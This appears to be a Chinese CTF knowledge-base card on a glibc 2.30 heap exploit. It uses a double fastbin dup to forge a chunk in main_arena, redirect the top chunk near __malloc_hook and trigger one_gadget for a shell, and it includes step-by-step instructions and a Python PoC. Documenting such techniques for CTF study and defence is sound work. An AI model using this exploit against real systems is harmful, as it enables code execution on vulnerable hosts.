---
id: binary-pwn-heap-fastbin-dup-mainarena-top-hook-0x24
title: glibc 2.30 禁 0x70 块的 fastbin dup 变种：两轮 dup 在 main_arena 伪造 0x60 块改写 top，绕过 2.29 top size 检查打 __malloc_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: fastbin-dup-mainarena-fake-chunk-top-hijack-hook-minus-0x24
tags:
- pwn
- heap
- glibc-2.30
- fastbin-dup
- double-free
- main-arena
- top-chunk
- malloc-hook
- one-gadget
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1074
  verified_at: '2026-12-11T19:49:47+08:00'
  notes: 已对照原文核对全部段落（无图）：libc 2.30 全保护、无 tcache、double-free、禁 0x70 块，两轮 fastbin dup（0x48 轮污染 main_arena+0x28 为 0x61 造 main_arena+0x20 假块；0x58 轮 fd 指假块后第四次分配写入 p64(0)*6+p64(__malloc_hook-0x24) 改 arena->top），0x78 申请从假 top 切到 __malloc_hook-0x14，0x14 填充后 one_gadget，下次 malloc 触发，步骤与 PoC 均与原文一致；dedup 与 glibc 2.23 同骨架卡为 related（触发条件/环境/检查绕过不同），非重复。未验证点：-0x1c 处 size 具体值与 one_gadget 约束的实机可用性未执行 exp 验证（原文亦未展开）。
url: /docs/binary/pwn/heap/binary-pwn-heap-fastbin-dup-mainarena-top-hook-0x24/
draft: false
kb_aliases:
- fastbin dup 变种打法
- 禁 0x70 块的 fastbin dup
- main_arena 伪造 0x60 块改 top
- __malloc_hook-0x24
- top chunk 指针劫持 malloc_hook
- 2.29 corrupted top size 绕过
- 两轮 fastbin dup
---

## 一句话结论

当题目禁止申请 0x70 大小的 chunk（从而无法用经典的 `fd = __malloc_hook-0x23` 任意分配）且没有 tcache、只有 double-free 可用时，可以用两轮 fastbin dup：第一轮把某个 fastbin 头槽（`main_arena+0x28`）污染成 `0x61`，在 `main_arena+0x20` 处造出一个合法的 0x60 fastbin 假块；第二轮借这个假块拿到 arena 内的写权限，把 `arena->top` 改成 `__malloc_hook-0x24`（选这个偏移是为了通过 glibc 2.29 新增的 `corrupted top size` 检查），随后一次 0x78 申请就从假 top 切出与 `__malloc_hook` 重叠的块，写入 one_gadget 后由下一次 malloc 触发拿 shell。

## 原理

- 经典 fastbin dup 任意分配依赖 0x70 bin：`__malloc_hook-0x23` 处 `+8` 的字节恰为 `0x7f`，与 0x70 块大小掩码匹配，malloc 返回 `__malloc_hook-0x13`，填充 0x13 字节即可覆盖 `__malloc_hook`。若程序把请求大小限制为 2~0x58 与 0x69~0x78（即只禁掉 0x59~0x68 这些会生成 0x70 块的大小），这条路被堵死。
- fastbin 的 double-free 检查只比较被释放块与当前 bin 头是否相同，按 A→B→A 顺序释放即可绕过；释放后指针不清空，形成可重复分配的重叠块。
- 关键观察一：fastbin 链表头指针数组 `fastbinsY[10]` 位于 `main_arena` 很靠前的位置，紧邻其后就是 `top` 指针。改写 fastbin 头槽等价于向 arena 结构内写入受控 qword。
- 关键观察二：malloc 从 fastbin 取块的顺序是先读 `victim->fd` 更新头指针、再把块返回给调用者写入。因此第一轮 dup（0x50 bin）连续三次分配 A、B、A 并都写入 `0x61` 后，第三次分配时头指针已被前一次写入的 `0x61` 接管，`fastbinsY` 中 0x50 bin 的头槽（`main_arena+0x28`）最终等于 `0x61`。这个槽恰好是 `main_arena+0x20` 处假块的 size 字段，于是 arena 内出现一个 size=0x61 的合法 0x60-bin 块，user data 从 `main_arena+0x30` 开始。
- 第二轮 dup（0x60 bin）把已释放块的 fd 改成 `main_arena+0x20`，消费三次后下一次 malloc 便从 arena 内"分配"出假块，写入 `p64(0)*6 + p64(__malloc_hook-0x24)`，覆盖到 `main_arena+0x60` 的 `top` 指针。
- glibc 2.29 起 `_int_malloc` 的 use_top 路径新增检查：`size = chunksize(av->top); if (size > av->system_mem) malloc_printerr("malloc(): corrupted top size")`。直接把 top 指到 `__malloc_hook` 附近时，top+8 读到的 8 字节若被解释成超大 size 就会 abort；选 `__malloc_hook-0x24` 使得 top+8（即 `__malloc_hook-0x1c`）处的值小而合法（≤ system_mem），同时仍满足 `size >= nb + MINSIZE`，malloc 才会按 top 正常切分而不是转去 sysmalloc。
- 切分返回的 user data 在 `top+0x10 = __malloc_hook-0x14`；写入 4 字节 `aaaa` + 0x10 字节零作为 0x14 字节填充后，one_gadget 地址恰好落在 `__malloc_hook`。之后任意一次 malloc（大小在各 hook 仍生效的 glibc ≤2.33）都会调用 `__malloc_hook`，跳转 one_gadget。
- 该手法依赖 `main_arena` 布局与 `__malloc_hook` 的存在；glibc 2.34 起 hook 被移除，且 `main_arena` 符号不再导出，思路失效。

## 触发条件

- CTF/授权环境中运行的堆题：存在 double-free（或可改写已释放 fastbin 块的 fd），程序释放后不清指针，能重复分配重叠块。
- glibc 版本带 `__malloc_hook`（≤2.33），且题目禁掉了 0x70 块（经典的 malloc_hook-0x23 打法不可用）；无 tcache 或 tcache 被打满后走 fastbin。
- 已有 libc 基址泄露；本题通过在未初始化栈缓冲区上输入超长"密码"前缀，借 `%s` 打印残留栈上的 libc 指针泄露（本题偏移 `leak-0x3b1420`）。
- 能触发至少一次后续 malloc 以执行 hook。

## 利用步骤

1. 泄露 libc 基址（本题为未初始化缓冲区残留地址；其他题可用 unsorted bin 等常规方式）。
2. 第一轮 fastbin dup（0x48 请求，0x50 块）：按 A、B、A 释放绕过检查，再连续三次分配并都写入 `p64(0x61)`，把 0x50-bin 头槽 `main_arena+0x28` 污染成 `0x61`，等价于在 `main_arena+0x20` 造出 size=0x61 的假块。
3. 第二轮 fastbin dup（0x58 请求，0x60 块）：同样 A、B、A 释放，三次分配均写入 `p64(main_arena+0x20)` 把 fd 链指到假块，第四次分配即从 `main_arena+0x30` 返回，写入 `p64(0)*6 + p64(__malloc_hook-0x24)` 覆盖 `arena->top`。
4. 发起 0x78 请求：malloc 从假 top 切分，返回 user data `__malloc_hook-0x14`；写入 0x14 字节填充 + one_gadget 地址，精确覆盖 `__malloc_hook`。
5. 再发起一次合法大小的申请（如 0x18）触发 `__malloc_hook`，执行 one_gadget 获 shell。

## PoC（关键步骤，偏移随 libc 版本变化）

```python
# 第一轮：0x50 块 dup，把 0x50-bin 头槽(main_arena+0x28)写坏成 0x61
#         即在 main_arena+0x20 造出 size=0x61 的 fake chunk，供 0x60-bin 使用
add(0x48, b"0"); add(0x48, b"1")
free(0); free(1); free(0)                      # A,B,A 绕过 fasttop 检查
add(0x48, p64(0x61)); add(0x48, p64(0x61)); add(0x48, p64(0x61))

# 第二轮：0x60 块 dup，fd 指向 arena 内假块
add(0x58, b"5"); add(0x58, b"6")
free(5); free(6); free(5)
fake = libc.sym.main_arena + 0x20
add(0x58, p64(fake)); add(0x58, p64(fake)); add(0x58, p64(fake))
add(0x58, p64(0)*6 + p64(libc.sym.__malloc_hook - 0x24))   # 覆盖 arena->top

# 从假 top 切块：user data = __malloc_hook-0x14
add(0x78, b"aaaa" + b"\x00"*0x10 + p64(libc.address + 0xe1fa1))  # 0x14 填充后正好落在 hook
add(0x18, b"cat flag.txt")                     # 下一次 malloc 触发 __malloc_hook
```

## 变体与关联

- glibc 2.23 同类骨架：借溢出在 main_arena 内造 0x61 槽点、改 top 指向 hook 区，见 [[binary-pwn-heap-mainarena-fake-fastbin-topchunk-malloc-hook]]；该卡没有 2.29+ top size 检查这一约束，top 目标偏移也不同。
- 经典 fastbin dup 任意分配（`__malloc_hook-0x23`，依赖 0x7f 字节作 size）：见 [[binary-pwn-heap-glibc223-uaf-fastbin-dup-malloc-hook-realloc-onegadget]]。
- tcache 存在时可先把 tcache 打满再走 fastbin，或直接 tcache poisoning 打 `__free_hook`：见 [[binary-pwn-heap-glibc231-fastbin-stash-tcache-freehook-system]]。
- 无 edit、仅一次 free 等约束下的 fastbin 变体：[[binary-pwn-heap-house-of-orange-single-free-fastbin-malloc-hook-onegadget]]、[[binary-pwn-heap-delete-compaction-stale-slot-fastbin-dup]]。
- 若 top 指针原本可控且可改 size，可用 House of Force 直接挪 top；本卡是在禁 0x70 块前提下先用 fastbin 拿 arena 写权限再改 top 的绕法。

## 检测与防御

- CTF 场景手法记录。现实防御：升级 glibc 至移除 malloc hooks 的版本（≥2.34）；启用 tcache/fastbin 一致性检查与 hardened allocator（Scudo、Hardened Malloc）；对 double-free/UAF 类缺陷做代码审计与类型安全改造。
- 堆题设计视角：限制 malloc 大小并不能阻止 fastbin dup，真正的缓解是避免可重复 free（释放清指针、加引用计数）与升级分配器。
